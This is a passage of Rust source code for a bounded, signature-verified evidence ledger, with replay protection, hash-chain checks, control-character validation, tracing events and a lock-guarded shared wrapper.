        expected_hash: String,
        provided_hash: String,
    },
    /// Shared ledger access is permanently halted after a poisoned lock.
    LockPoisoned,
    /// Entry contains control characters in metadata fields - prevents log injection.
    InvalidControlCharacters { field: String, reason: String },
    /// Evidence payload failed domain-specific validation before append.
    InvalidEvidence { reason: String },
}

impl fmt::Display for LedgerError {
    fn fmt(&self, f: &mut fmt::Formatter<'_>) -> fmt::Result {
        match self {
            Self::ZeroEntryCapacity => write!(f, "ledger max_entries must be at least 1"),
            Self::EntryTooLarge {
                entry_size,
                max_bytes,
            } => write!(
                f,
                "entry size {entry_size} exceeds max_bytes budget {max_bytes}"
            ),
            Self::SpillError { reason } => write!(f, "spill write failed: {reason}"),
            Self::SignatureInvalid { reason } => {
                write!(f, "signature verification failed: {reason}")
            }
            Self::ReplayAttack {
                timestamp_ms,
                signature,
            } => {
                write!(
                    f,
                    "replay attack: timestamp {} signature {} already seen",
                    timestamp_ms, signature
                )
            }
            Self::HashChainBroken {
                expected_hash,
                provided_hash,
            } => {
                write!(
                    f,
                    "hash chain broken: expected {} got {}",
                    expected_hash, provided_hash
                )
            }
            Self::LockPoisoned => {
                write!(f, "shared evidence ledger lock poisoned; refusing access")
            }
            Self::InvalidControlCharacters { field, reason } => {
                write!(f, "control characters in {}: {}", field, reason)
            }
            Self::InvalidEvidence { reason } => write!(f, "invalid evidence: {reason}"),
        }
    }
}

impl std::error::Error for LedgerError {}

// ── LedgerSnapshot ──────────────────────────────────────────────────

/// A consistent, cloneable snapshot of the ledger state.
#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct LedgerSnapshot {
    pub entries: Vec<(EntryId, EvidenceEntry)>,
    pub total_appended: u64,
    pub total_evicted: u64,
    pub current_bytes: usize,
    pub capacity: LedgerCapacity,
}

/// Exportable counters for observability backends.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct LedgerMetrics {
    pub retained_entries: usize,
    pub total_appended: u64,
    pub total_evicted: u64,
    pub current_bytes: usize,
    pub max_entries: usize,
    pub max_bytes: usize,
}

// ── LedgerCapacity ──────────────────────────────────────────────────

/// Configuration for ring buffer capacity.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct LedgerCapacity {
    pub max_entries: usize,
    pub max_bytes: usize,
}

impl LedgerCapacity {
    /// Construct a bounded capacity configuration for an evidence ledger.
    ///
    /// # Examples
    ///
    /// ```rust
    /// use frankenengine_node::observability::evidence_ledger::LedgerCapacity;
    ///
    /// let capacity = LedgerCapacity::new(128, 4096);
    /// assert_eq!(capacity.max_entries, 128);
    /// assert_eq!(capacity.max_bytes, 4096);
    /// ```
    pub fn new(max_entries: usize, max_bytes: usize) -> Self {
        Self {
            max_entries,
            max_bytes,
        }
    }
}

/// Type alias for configuration-style usage.
pub type LedgerConfig = LedgerCapacity;

#[cfg(test)]
fn format_ledger_init_event(capacity: &LedgerCapacity) -> String {
    format!(
        "{}: evidence ledger initialized: max_entries={}, max_bytes={}",
        event_codes::LEDGER_CAPACITY_WARN,
        capacity.max_entries,
        capacity.max_bytes,
    )
}

#[cfg(test)]
fn format_ledger_zero_capacity_event(entry: &EvidenceEntry) -> String {
    format!(
        "{}: append rejected because max_entries=0, epoch={}",
        event_codes::LEDGER_CAPACITY_WARN,
        entry.epoch_id,
    )
}

#[cfg(test)]
fn format_ledger_entry_too_large_event(
    entry_size: usize,
    max_bytes: usize,
    epoch_id: u64,
) -> String {
    format!(
        "{}: entry size {} exceeds max_bytes {}, epoch={}",
        event_codes::LEDGER_CAPACITY_WARN,
        entry_size,
        max_bytes,
        epoch_id,
    )
}

#[cfg(test)]
fn format_ledger_append_event(id: EntryId, entry: &EvidenceEntry, entry_size: usize) -> String {
    format!(
        "{}: entry={}, decision={}, epoch={}, size={}",
        event_codes::LEDGER_APPEND,
        id,
        entry.decision_id.as_str(),
        entry.epoch_id,
        entry_size,
    )
}

#[cfg(test)]
fn format_ledger_eviction_event(
    evicted_id: EntryId,
    evicted_entry: &EvidenceEntry,
    evicted_size: usize,
) -> String {
    format!(
        "{}: evicted entry_id={}, decision={}, epoch={}, freed_bytes={}",
        event_codes::LEDGER_EVICTION,
        evicted_id,
        evicted_entry.decision_id.as_str(),
        evicted_entry.epoch_id,
        evicted_size,
    )
}

#[cfg(test)]
fn format_ledger_spill_event(id: EntryId, bytes: usize) -> String {
    format!(
        "{}: spill wrote entry={}, bytes={}",
        event_codes::LEDGER_SPILL,
        id,
        bytes,
    )
}

#[cfg(test)]
fn format_ledger_lock_poison_fail_closed_event() -> &'static str {
    "EVD-LEDGER-005: evidence ledger lock poisoned; refusing shared access"
}

fn emit_ledger_init_event(capacity: &LedgerCapacity) {
    tracing::info!(
        event_code = event_codes::LEDGER_CAPACITY_WARN,
        max_entries = capacity.max_entries,
        max_bytes = capacity.max_bytes,
        "evidence ledger initialized"
    );
}

fn emit_ledger_zero_capacity_event(entry: &EvidenceEntry) {
    tracing::warn!(
        event_code = event_codes::LEDGER_CAPACITY_WARN,
        epoch = entry.epoch_id,
        "append rejected because max_entries=0"
    );
}

fn emit_ledger_entry_too_large_event(entry_size: usize, max_bytes: usize, epoch_id: u64) {
    tracing::warn!(
        event_code = event_codes::LEDGER_CAPACITY_WARN,
        entry_size,
        max_bytes,
        epoch = epoch_id,
        "entry exceeds evidence ledger max_bytes"
    );
}

fn emit_ledger_append_event(id: EntryId, entry: &EvidenceEntry, entry_size: usize) {
    tracing::debug!(
        event_code = event_codes::LEDGER_APPEND,
        entry = %id,
        decision = entry.decision_id.as_str(),
        epoch = entry.epoch_id,
        size = entry_size,
        "evidence ledger append"
    );
}

fn emit_ledger_eviction_event(
    evicted_id: EntryId,
    evicted_entry: &EvidenceEntry,
    evicted_size: usize,
) {
    tracing::debug!(
        event_code = event_codes::LEDGER_EVICTION,
        entry = %evicted_id,
        decision = evicted_entry.decision_id.as_str(),
        epoch = evicted_entry.epoch_id,
        freed_bytes = evicted_size,
        "evidence ledger eviction"
    );
}

fn emit_ledger_spill_event(id: EntryId, bytes: usize) {
    tracing::debug!(
        event_code = event_codes::LEDGER_SPILL,
        entry = %id,
        bytes,
        "evidence ledger spill write"
    );
}

fn emit_ledger_lock_poison_fail_closed_event() {
    tracing::error!(
        event_code = event_codes::LEDGER_LOCK_POISON_RECOVERED,
        "evidence ledger lock poisoned; refusing shared access"
    );
}

fn emit_disk_monitoring_error(path: &Path, error: &str) {
    tracing::warn!(
        path = %path.display(),
        error,
        "evidence ledger disk monitoring error"
    );
}

fn emit_ledger_circuit_breaker_opened() {
    tracing::warn!(
        event_code = event_codes::LEDGER_CIRCUIT_BREAKER_OPEN,
        mode = "memory_only",
        "evidence ledger circuit breaker opened"
    );
}

fn emit_ledger_circuit_breaker_closed() {
    tracing::info!(
        event_code = event_codes::LEDGER_CIRCUIT_BREAKER_CLOSED,
        "evidence ledger circuit breaker closed"
    );
}

fn emit_ledger_spill_skipped(id: EntryId) {
    tracing::warn!(
        event_code = event_codes::LEDGER_CIRCUIT_BREAKER_OPEN,
        entry = %id,
        mode = "memory_only",
        "evidence ledger spill write skipped"
    );
}

fn emit_ledger_emergency_halt_activated() {
    tracing::warn!(
        event_code = event_codes::LEDGER_EMERGENCY_HALT,
        "evidence ledger emergency halt activated; spill writes disabled"
    );
}

fn emit_ledger_emergency_halt_cleared() {
    tracing::info!(
        event_code = event_codes::LEDGER_EMERGENCY_HALT,
        "evidence ledger emergency halt cleared"
    );
}

// ── EvidenceLedger ──────────────────────────────────────────────────

/// Bounded ring buffer for evidence entries.
///
/// When capacity is exceeded, the oldest entry is evicted (FIFO).
/// The ledger enforces both `max_entries` and `max_bytes` independently.
/// All entries must be signed with the trusted verifying key to prevent injection attacks.
pub struct EvidenceLedger {
    capacity: LedgerCapacity,
    entries: VecDeque<(EntryId, EvidenceEntry, usize)>,
    next_id: u64,
    total_appended: u64,
    total_evicted: u64,
    current_bytes: usize,
    /// Verifying key for signature verification of evidence entries
    verifying_key: Option<VerifyingKey>,
    /// Bounded replay-prevention window in append order, with precomputed
    /// timestamp bytes for the constant-time replay scan.
    seen_signatures: VecDeque<ReplayKey>,
    /// bd-17pb5: Miss prefilter for replay-window scans. Counts hash values of
    /// replay keys so truncated-hash collisions cannot suppress retained keys.
    replay_key_hashes: HashMap<u64, usize>,
    /// Hash of the last appended entry for hash chain integrity
    last_entry_hash: Option<EntryHash>,
}

impl EvidenceLedger {
    /// Validate that a string field contains no control characters that could enable log injection.
    /// Rejects CR, LF, ESC, NUL, and other control characters (ASCII 0-31 except printable whitespace).
    fn validate_text_field(field_name: &str, value: &str) -> Result<(), LedgerError> {
        for (pos, byte) in value.bytes().enumerate() {
            if byte < 32 && byte != b' ' && byte != b'\t' {
                let control_char = match byte {
                    0 => "NUL (0x00)".to_string(),
                    9 => "TAB (0x09)".to_string(), // Allow tab in some contexts but flag for visibility
                    10 => "LF (0x0A)".to_string(),
                    13 => "CR (0x0D)".to_string(),
                    27 => "ESC (0x1B)".to_string(),
                    _ => format!("0x{:02X}", byte),
                };
                return Err(LedgerError::InvalidControlCharacters {
                    field: field_name.to_string(),
                    reason: format!("control character {} at position {}", control_char, pos),
                });
            }
        }
        Ok(())
    }

    fn validate_append(
        &self,
        mut entry: EvidenceEntry,
    ) -> Result<(EvidenceEntry, usize, EntryHash, Option<ReplaySignature>), LedgerError> {
        if self.capacity.max_entries == 0 {
            emit_ledger_zero_capacity_event(&entry);
            return Err(LedgerError::ZeroEntryCapacity);
        }

        // SECURITY: Validate text fields for control characters to prevent log injection attacks.
        // Check before signature verification to fail-closed on malicious input.
        Self::validate_text_field("schema_version", &entry.schema_version)?;
        if let Some(ref entry_id) = entry.entry_id {
            Self::validate_text_field("entry_id", entry_id)?;
        }
        Self::validate_text_field("decision_id", &entry.decision_id)?;
        Self::validate_text_field("decision_time", &entry.decision_time)?;
        Self::validate_text_field("trace_id", &entry.trace_id)?;
        Self::validate_text_field("signature", &entry.signature)?;
        Self::validate_text_field("prev_entry_hash", &entry.prev_entry_hash)?;

        let payload_json_bytes = serialized_json_bytes(&entry.payload).ok();

        let mut replay_signature = None;
        if let Some(verifying_key) = &self.verifying_key {
            // SECURITY: Verify signature first to prevent injection attacks.
            let signature_bytes = verify_evidence_entry_bytes_with_payload_bytes(
                &entry,
                verifying_key,
                payload_json_bytes.as_deref(),
            )?;

            // SECURITY: Check for replay attacks - reject duplicate timestamp+signature combinations.
            // Use constant-time comparison to prevent timing side-channel attacks.
            if self.is_replay_attack_ct_bytes(entry.timestamp_ms, &signature_bytes) {
                return Err(LedgerError::ReplayAttack {
                    timestamp_ms: entry.timestamp_ms,
                    signature: entry.signature.clone(),
                });
            }
            replay_signature = Some(signature_bytes);
        }

        let expected_prev_hash = self
            .last_entry_hash
            .as_ref()
            .map_or_else(String::new, encode_entry_hash);

        // The legacy standalone contract permits the ledger to fill in or
        // normalize the predecessor. Doing that to a chained signature would
        // invalidate the signed entry after verification, so require an exact
        // match even when the supplied predecessor is empty.
        if evidence_entry_has_chained_signature(&entry)
            && !constant_time::ct_eq(&entry.prev_entry_hash, &expected_prev_hash)
        {
            return Err(LedgerError::HashChainBroken {
                expected_hash: expected_prev_hash,
                provided_hash: entry.prev_entry_hash.clone(),
            });
        }

        // SECURITY: Validate hash chain integrity if client provided prev_entry_hash
        if !entry.prev_entry_hash.is_empty() {
            match &self.last_entry_hash {
                Some(expected_bytes) => {
                    // Decode provided hex to bytes for constant-time comparison
                    match hex::decode(&entry.prev_entry_hash) {
                        Ok(provided_bytes) if provided_bytes.len() == SHA256_DIGEST_BYTES => {
                            // SECURITY: Use constant-time byte comparison to prevent timing attacks
                            if !crate::security::constant_time::ct_eq_bytes(
                                expected_bytes,
                                &provided_bytes,
                            ) {
                                return Err(LedgerError::HashChainBroken {
                                    expected_hash: encode_entry_hash(expected_bytes),
                                    provided_hash: entry.prev_entry_hash.clone(),
                                });
                            }
                        }
                        _ => {
                            // Invalid hex or wrong length
                            return Err(LedgerError::HashChainBroken {
                                expected_hash: encode_entry_hash(expected_bytes),
                                provided_hash: entry.prev_entry_hash.clone(),
                            });
                        }
                    }
                }
                None => {
                    // No previous hash expected but one was provided
                    if !entry.prev_entry_hash.is_empty() {
                        return Err(LedgerError::HashChainBroken {
                            expected_hash: String::new(),
                            provided_hash: entry.prev_entry_hash.clone(),
                        });
                    }
                }
            }
        }

        let epoch_id = entry.epoch_id;
        entry.prev_entry_hash = expected_prev_hash;
        let (normalized_entry, entry_size) = if let Some(ref payload_bytes) = payload_json_bytes {
            // Use optimized version to avoid duplicate payload serialization
            entry_with_server_computed_size_with_payload_bytes(entry, payload_bytes)
        } else {
            // Fallback to original version if payload serialization failed
            entry_with_server_computed_size(entry)
        };

        if entry_size > self.capacity.max_bytes {
            emit_ledger_entry_too_large_event(entry_size, self.capacity.max_bytes, epoch_id);
            return Err(LedgerError::EntryTooLarge {
                entry_size,
                max_bytes: self.capacity.max_bytes,
            });
        }

        let entry_hash = compute_entry_hash_bytes_with_payload_bytes(
            &normalized_entry,
            payload_json_bytes.as_deref(),
        );

        Ok((normalized_entry, entry_size, entry_hash, replay_signature))
    }

    /// Check for replay attacks using constant-time comparison to prevent timing side-channels.
    /// This prevents attackers from distinguishing known vs unknown signatures via response timing.
    #[cfg(test)]
    fn is_replay_attack_ct(&self, timestamp_ms: u64, signature: &str) -> bool {
        let Ok(signature_bytes) = decode_replay_signature(signature) else {
            return false;
        };
        self.is_replay_attack_ct_bytes(timestamp_ms, &signature_bytes)
    }

    fn is_replay_attack_ct_bytes(&self, timestamp_ms: u64, signature: &ReplaySignature) -> bool {
        // bd-3ml3u fix: Remove early-return to prevent timing leaks about replay-key presence
        // and position. Collapse the timestamp+signature pair into one fixed-width key so each
        // retained entry needs only a single constant-time comparison.
        let replay_key = replay_key(timestamp_ms, signature);

        // bd-17pb5: Use miss prefilter to quickly eliminate obvious misses.
        // If the hash is not in our prefilter set, we know the key is definitely not present.
        let replay_key_hash_value = replay_key_hash(&replay_key);
        if !matches!(
            self.replay_key_hashes.get(&replay_key_hash_value),
            Some(count) if *count > 0
        ) {
            // Definitely not present, skip expensive constant-time scan
            return false;
        }

        // Hash collision possible - must do full constant-time scan.
        // Scan both contiguous VecDeque slices without short-circuiting so replay-key
        // position and wraparound layout cannot affect timing.
        let (front, back) = self.seen_signatures.as_slices();
        replay_key_seen_in_slice_ct(&replay_key, front)
            | replay_key_seen_in_slice_ct(&replay_key, back)
    }

    fn append_prevalidated(
        &mut self,
        entry: EvidenceEntry,
        entry_size: usize,
        entry_hash: EntryHash,
        replay_signature: Option<ReplaySignature>,
    ) -> EntryId {
        // Evict oldest entries to make room
        while self.entries.len() >= self.capacity.max_entries && !self.entries.is_empty() {
            self.evict_oldest();
        }
        while self.current_bytes.saturating_add(entry_size) > self.capacity.max_bytes
            && !self.entries.is_empty()
        {
            self.evict_oldest();
        }

        let id = EntryId(self.next_id);
        self.next_id = self.next_id.saturating_add(1);
        self.total_appended = self.total_appended.saturating_add(1);
        self.current_bytes = self.current_bytes.saturating_add(entry_size);

        if let Some(signature) = replay_signature {
            self.remember_seen_signature(entry.timestamp_ms, signature);
        }

        emit_ledger_append_event(id, &entry, entry_size);

        self.last_entry_hash = Some(entry_hash);

        self.entries.push_back((id, entry, entry_size));
        id
    }

    /// Compute SHA-256 hash of an entry for hash chain integrity.
    #[cfg(test)]
    fn compute_entry_hash(&self, entry: &EvidenceEntry) -> EntryHash {
        compute_entry_hash_bytes(entry)
    }

    /// Create a new evidence ledger with the given capacity.
    ///
    /// # Examples
    ///
    /// ```rust
    /// use frankenengine_node::observability::evidence_ledger::{EvidenceLedger, LedgerCapacity};
    ///
    /// let ledger = EvidenceLedger::new(LedgerCapacity::new(16, 4096));
    /// assert!(ledger.is_empty());
    /// ```
    pub fn new<C>(capacity: C) -> Self
    where
        C: Into<LedgerCapacity>,
    {
        Self::with_optional_verifying_key(capacity.into(), None)
    }

    /// Create a new evidence ledger with signature verification enabled.
    ///
    /// # Examples
    ///
    /// ```rust
    /// use ed25519_dalek::SigningKey;
    /// use frankenengine_node::observability::evidence_ledger::{EvidenceLedger, LedgerCapacity};
    ///
    /// let signing_key = SigningKey::from_bytes(&[7_u8; 32]);
    /// let ledger =
    ///     EvidenceLedger::with_verifying_key(LedgerCapacity::new(16, 4096), signing_key.verifying_key());
    /// assert!(ledger.is_empty());
    /// ```
    pub fn with_verifying_key(capacity: LedgerCapacity, verifying_key: VerifyingKey) -> Self {
        Self::with_optional_verifying_key(capacity, Some(verifying_key))
    }

    fn with_optional_verifying_key(
        capacity: LedgerCapacity,
        verifying_key: Option<VerifyingKey>,
    ) -> Self {
        emit_ledger_init_event(&capacity);
        Self {
            capacity,
            entries: VecDeque::new(),
            next_id: 1,
            total_appended: 0,
            total_evicted: 0,
            current_bytes: 0,
            verifying_key,
            seen_signatures: VecDeque::new(),
            replay_key_hashes: HashMap::new(),
            last_entry_hash: None,
        }
    }

    fn retain_replay_key_hash(&mut self, replay_key_hash_value: u64) {
        if let Some(count) = self.replay_key_hashes.get_mut(&replay_key_hash_value) {
            *count = count.saturating_add(1);
        } else {
            self.replay_key_hashes.insert(replay_key_hash_value, 1);
        }
    }

    fn release_replay_key_hash(&mut self, replay_key_hash_value: u64) {
        let remove_entry = match self.replay_key_hashes.get_mut(&replay_key_hash_value) {
            Some(count) if *count > 1 => {
                *count -= 1;
                false
            }
            Some(_) => true,
            None => false,
        };
        if remove_entry {
            self.replay_key_hashes.remove(&replay_key_hash_value);
        }
    }

    fn remember_seen_signature(&mut self, timestamp_ms: u64, signature: ReplaySignature) {
        let replay_window = self.capacity.max_entries.max(MIN_SEEN_SIGNATURES);
        let new_replay_key = replay_key(timestamp_ms, &signature);

        // bd-17pb5: Add to miss prefilter index
        let new_hash = replay_key_hash(&new_replay_key);
        self.retain_replay_key_hash(new_hash);

        self.seen_signatures.push_back(new_replay_key);

        // Remove old entries and their hashes when exceeding window size
        while self.seen_signatures.len() > replay_window {
            if let Some(old_replay_key) = self.seen_signatures.pop_front() {
                // bd-17pb5: Remove from miss prefilter index
                let old_hash = replay_key_hash(&old_replay_key);
                self.release_replay_key_hash(old_hash);
            }
        }
    }

    /// Return the capacity configuration.
    ///
    /// # Examples
    ///
    /// ```rust
    /// use frankenengine_node::observability::evidence_ledger::{EvidenceLedger, LedgerCapacity};
    ///
    /// let ledger = EvidenceLedger::new(LedgerCapacity::new(4, 1024));
    /// assert_eq!(ledger.capacity().max_entries, 4);
    /// ```
    pub fn capacity(&self) -> &LedgerCapacity {
        &self.capacity
    }

    /// Return the current number of entries.
    ///
    /// # Examples
    ///
    /// ```rust
    /// use frankenengine_node::observability::evidence_ledger::{EvidenceLedger, LedgerCapacity, test_entry};
    ///
    /// let mut ledger = EvidenceLedger::new(LedgerCapacity::new(4, 4096));
    /// ledger.append(test_entry("DEC-001", 1)).unwrap();
    /// assert_eq!(ledger.len(), 1);
    /// ```
    pub fn len(&self) -> usize {
        self.entries.len()
    }

    /// Return whether the ledger is empty.
    ///
    /// # Examples
    ///
    /// ```rust
    /// use frankenengine_node::observability::evidence_ledger::{EvidenceLedger, LedgerCapacity};
    ///
    /// let ledger = EvidenceLedger::new(LedgerCapacity::new(4, 4096));
    /// assert!(ledger.is_empty());
    /// ```
    pub fn is_empty(&self) -> bool {
        self.entries.is_empty()
    }

    /// Return the current byte usage.
    ///
    /// # Examples
    ///
    /// ```rust
    /// use frankenengine_node::observability::evidence_ledger::{EvidenceLedger, LedgerCapacity, test_entry};
    ///
    /// let mut ledger = EvidenceLedger::new(LedgerCapacity::new(4, 4096));
    /// ledger.append(test_entry("DEC-001", 1)).unwrap();
    /// assert!(ledger.current_bytes() > 0);
    /// ```
    pub fn current_bytes(&self) -> usize {
        self.current_bytes
    }

    /// Return total entries ever appended.
    ///
    /// # Examples
    ///
    /// ```rust
    /// use frankenengine_node::observability::evidence_ledger::{EvidenceLedger, LedgerCapacity, test_entry};
    ///
    /// let mut ledger = EvidenceLedger::new(LedgerCapacity::new(4, 4096));
    /// ledger.append(test_entry("DEC-001", 1)).unwrap();
    /// assert_eq!(ledger.total_appended(), 1);
    /// ```
    pub fn total_appended(&self) -> u64 {
        self.total_appended
    }

    /// Return total entries evicted.
    ///
    /// # Examples
    ///
    /// ```rust
    /// use frankenengine_node::observability::evidence_ledger::{EvidenceLedger, LedgerCapacity, test_entry};
    ///
    /// let mut ledger = EvidenceLedger::new(LedgerCapacity::new(1, 4096));
    /// ledger.append(test_entry("DEC-001", 1)).unwrap();
    /// ledger.append(test_entry("DEC-002", 2)).unwrap();
    /// assert_eq!(ledger.total_evicted(), 1);
    /// ```
    pub fn total_evicted(&self) -> u64 {
        self.total_evicted
    }

    /// Return counters suitable for metrics export.
    ///
    /// # Examples
    ///
    /// ```rust
    /// use frankenengine_node::observability::evidence_ledger::{EvidenceLedger, LedgerCapacity, test_entry};
    ///
    /// let mut ledger = EvidenceLedger::new(LedgerCapacity::new(4, 4096));
    /// ledger.append(test_entry("DEC-001", 1)).unwrap();
    /// let metrics = ledger.metrics();
    /// assert_eq!(metrics.retained_entries, 1);
    /// ```
    pub fn metrics(&self) -> LedgerMetrics {
        LedgerMetrics {
            retained_entries: self.entries.len(),
            total_appended: self.total_appended,
            total_evicted: self.total_evicted,
            current_bytes: self.current_bytes,
            max_entries: self.capacity.max_entries,
            max_bytes: self.capacity.max_bytes,
        }
    }

    /// Append an entry to the ledger.
    ///
    /// Evicts oldest entries as needed to stay within capacity bounds.
    /// Returns the assigned EntryId on success.
    ///
    /// # Examples
    ///
    /// ```rust
    /// use frankenengine_node::observability::evidence_ledger::{EvidenceLedger, EntryId, LedgerCapacity, test_entry};
    ///
    /// let mut ledger = EvidenceLedger::new(LedgerCapacity::new(4, 4096));
    /// let entry_id = ledger.append(test_entry("DEC-001", 1)).unwrap();
    /// assert_eq!(entry_id, EntryId(1));
    /// ```
    #[tracing::instrument(skip_all, fields(decision_id = %entry.decision_id))]
    pub fn append(&mut self, entry: EvidenceEntry) -> Result<EntryId, LedgerError> {
        #[cfg(feature = "profiling")]
        _profile_evidence_ledger_append_sentinel();

        #[cfg(feature = "profiling")]
        let start = Instant::now();

        let (entry, entry_size, entry_hash, replay_signature) = self.validate_append(entry)?;
        let result = self.append_prevalidated(entry, entry_size, entry_hash, replay_signature);

        #[cfg(feature = "profiling")]
        record_append_elapsed_us(start.elapsed().as_micros() as u64);

        Ok(result)
    }

    /// Verify and append an MMR root witness receipt as proof-of-anteriority evidence.
    pub fn append_mmr_root_witness_receipt(
        &mut self,
        receipt: &MmrRootWitnessReceipt,
        anchor: &MmrRootWitnessTrustAnchor,
        as_of_unix_seconds: u64,
    ) -> Result<(EntryId, MmrRootWitnessVerification), LedgerError> {
        let (entry, verification) =
            build_mmr_root_witness_evidence_entry(receipt, anchor, as_of_unix_seconds)?;
        let entry_id = self.append(entry)?;
        Ok((entry_id, verification))
    }

    /// Evict the oldest entry from the ring buffer.
    fn evict_oldest(&mut self) {
        if let Some((evicted_id, evicted_entry, evicted_size)) = self.entries.pop_front() {
            self.current_bytes = self.current_bytes.saturating_sub(evicted_size);
            self.total_evicted = self.total_evicted.saturating_add(1);

            emit_ledger_eviction_event(evicted_id, &evicted_entry, evicted_size);
        }
    }

    /// Iterate over the most recent N entries (newest last).
    ///
    /// # Examples
    ///
    /// ```rust
    /// use frankenengine_node::observability::evidence_ledger::{EvidenceLedger, LedgerCapacity, test_entry};
    ///
    /// let mut ledger = EvidenceLedger::new(LedgerCapacity::new(4, 4096));
    /// ledger.append(test_entry("DEC-001", 1)).unwrap();
    /// ledger.append(test_entry("DEC-002", 2)).unwrap();
    /// let recent: Vec<_> = ledger.iter_recent(1).collect();
    /// assert_eq!(recent[0].1.decision_id, "DEC-002");
    /// ```
    pub fn iter_recent(&self, n: usize) -> impl Iterator<Item = &(EntryId, EvidenceEntry, usize)> {
        let start = self.entries.len().saturating_sub(n);
        self.entries.iter().skip(start)
    }

    /// Iterate over all entries in order (oldest first).
    ///
    /// # Examples
    ///
    /// ```rust
    /// use frankenengine_node::observability::evidence_ledger::{EvidenceLedger, LedgerCapacity, test_entry};
    ///
    /// let mut ledger = EvidenceLedger::new(LedgerCapacity::new(4, 4096));
    /// ledger.append(test_entry("DEC-001", 1)).unwrap();
    /// let all: Vec<_> = ledger.iter_all().collect();
    /// assert_eq!(all.len(), 1);
    /// ```
    pub fn iter_all(&self) -> impl Iterator<Item = &(EntryId, EvidenceEntry, usize)> {
        self.entries.iter()
    }

    /// Return a consistent, cloneable snapshot for export.
    ///
    /// # Examples
    ///
    /// ```rust
    /// use frankenengine_node::observability::evidence_ledger::{EvidenceLedger, LedgerCapacity, test_entry};
    ///
    /// let mut ledger = EvidenceLedger::new(LedgerCapacity::new(4, 4096));
    /// ledger.append(test_entry("DEC-001", 1)).unwrap();
    /// let snapshot = ledger.snapshot();
    /// assert_eq!(snapshot.entries.len(), 1);
    /// ```
    pub fn snapshot(&self) -> LedgerSnapshot {
        LedgerSnapshot {
            entries: self
                .entries
                .iter()
                .map(|(id, entry, _)| (*id, entry.clone()))
                .collect(),
            total_appended: self.total_appended,
            total_evicted: self.total_evicted,
            current_bytes: self.current_bytes,
            capacity: self.capacity.clone(),
        }
    }
}

// ── SharedEvidenceLedger ────────────────────────────────────────────

/// Thread-safe wrapper for EvidenceLedger. `Send + Sync` for async tasks.
///
/// This stays a thin lock wrapper while the shared surface is limited to
/// synchronous append/snapshot access. Promote it only if callers start
/// building reply protocols, restart semantics, or other actor-style lifecycle
/// concerns around the ledger instead of simple bounded state access.
#[derive(Clone)]
pub struct SharedEvidenceLedger {
    inner: Arc<RwLock<EvidenceLedger>>,
    capacity: LedgerCapacity,
    poisoned: Arc<AtomicBool>,
}

impl SharedEvidenceLedger {
    /// Create a thread-safe ledger with the provided capacity.
    ///
    /// # Examples
    ///
    /// ```rust
    /// use frankenengine_node::observability::evidence_ledger::{LedgerCapacity, SharedEvidenceLedger};
    ///
    /// let ledger = SharedEvidenceLedger::new(LedgerCapacity::new(4, 4096));
    /// assert!(ledger.is_empty());
    /// ```
    pub fn new<C>(capacity: C) -> Self
    where
        C: Into<LedgerCapacity>,
    {
        let capacity = capacity.into();
        Self {
            inner: Arc::new(RwLock::new(EvidenceLedger::new(capacity.clone()))),
            capacity,
            poisoned: Arc::new(AtomicBool::new(false)),
        }
    }

    /// Create a thread-safe ledger with signature verification enabled.
    ///
    /// # Examples
    ///
    /// ```rust
    /// use ed25519_dalek::SigningKey;
    /// use frankenengine_node::observability::evidence_ledger::{LedgerCapacity, SharedEvidenceLedger};
    ///
    /// let signing_key = SigningKey::from_bytes(&[7_u8; 32]);
    /// let ledger = SharedEvidenceLedger::with_verifying_key(
    ///     LedgerCapacity::new(4, 4096),
    ///     signing_key.verifying_key(),
    /// );
    /// assert!(ledger.is_empty());
    /// ```
    pub fn with_verifying_key(capacity: LedgerCapacity, verifying_key: VerifyingKey) -> Self {
        Self {
            inner: Arc::new(RwLock::new(EvidenceLedger::with_verifying_key(
                capacity.clone(),
                verifying_key,
            ))),
            capacity,
            poisoned: Arc::new(AtomicBool::new(false)),
        }
    }

    /// Append a single entry through the shared wrapper.
    ///
    /// # Examples
    ///
    /// ```rust
    /// use frankenengine_node::observability::evidence_ledger::{LedgerCapacity, SharedEvidenceLedger, test_entry};
    ///
    /// let ledger = SharedEvidenceLedger::new(LedgerCapacity::new(4, 4096));
    /// ledger.append(test_entry("DEC-001", 1)).unwrap();
    /// assert_eq!(ledger.len(), 1);
    /// ```
    pub fn append(&self, entry: EvidenceEntry) -> Result<EntryId, LedgerError> {
        if self.is_poisoned() {
            return Err(LedgerError::LockPoisoned);
        }
        match self.inner.write() {
            Ok(mut ledger) => ledger.append(entry),
            Err(_) => {
                self.mark_poisoned();
                Err(LedgerError::LockPoisoned)
            }
        }
    }

    /// Return the number of retained entries in the shared ledger.
    ///
    /// # Examples
    ///
    /// ```rust
    /// use frankenengine_node::observability::evidence_ledger::{LedgerCapacity, SharedEvidenceLedger, test_entry};
    ///
    /// let ledger = SharedEvidenceLedger::new(LedgerCapacity::new(4, 4096));
    /// ledger.append(test_entry("DEC-001", 1)).unwrap();
    /// assert_eq!(ledger.len(), 1);
    /// ```
    pub fn len(&self) -> usize {
        if self.is_poisoned() {
            return 0;
        }
        match self.inner.read() {
            Ok(ledger) => ledger.len(),
            Err(_) => {
                self.mark_poisoned();
                0
            }
        }
    }

    /// Return whether the shared ledger has no retained entries.
    ///
    /// # Examples
    ///
    /// ```rust
    /// use frankenengine_node::observability::evidence_ledger::{LedgerCapacity, SharedEvidenceLedger};
    ///
    /// let ledger = SharedEvidenceLedger::new(LedgerCapacity::new(4, 4096));
    /// assert!(ledger.is_empty());
    /// ```
    pub fn is_empty(&self) -> bool {
        if self.is_poisoned() {
            return true;
        }
        match self.inner.read() {
            Ok(ledger) => ledger.is_empty(),
            Err(_) => {
                self.mark_poisoned();
                true
            }
        }
    }

    /// Clone the current shared ledger state into an exportable snapshot.
    ///
    /// # Examples
    ///
    /// ```rust
    /// use frankenengine_node::observability::evidence_ledger::{LedgerCapacity, SharedEvidenceLedger, test_entry};
    ///
    /// let ledger = SharedEvidenceLedger::new(LedgerCapacity::new(4, 4096));
    /// ledger.append(test_entry("DEC-001", 1)).unwrap();
    /// let snapshot = ledger.snapshot();
    /// assert_eq!(snapshot.entries.len(), 1);
    /// ```
    pub fn snapshot(&self) -> LedgerSnapshot {
        if self.is_poisoned() {
            return self.fail_closed_snapshot();
        }
        match self.inner.read() {
            Ok(ledger) => ledger.snapshot(),
            Err(_) => {
                self.mark_poisoned();
                self.fail_closed_snapshot()
            }
        }
    }

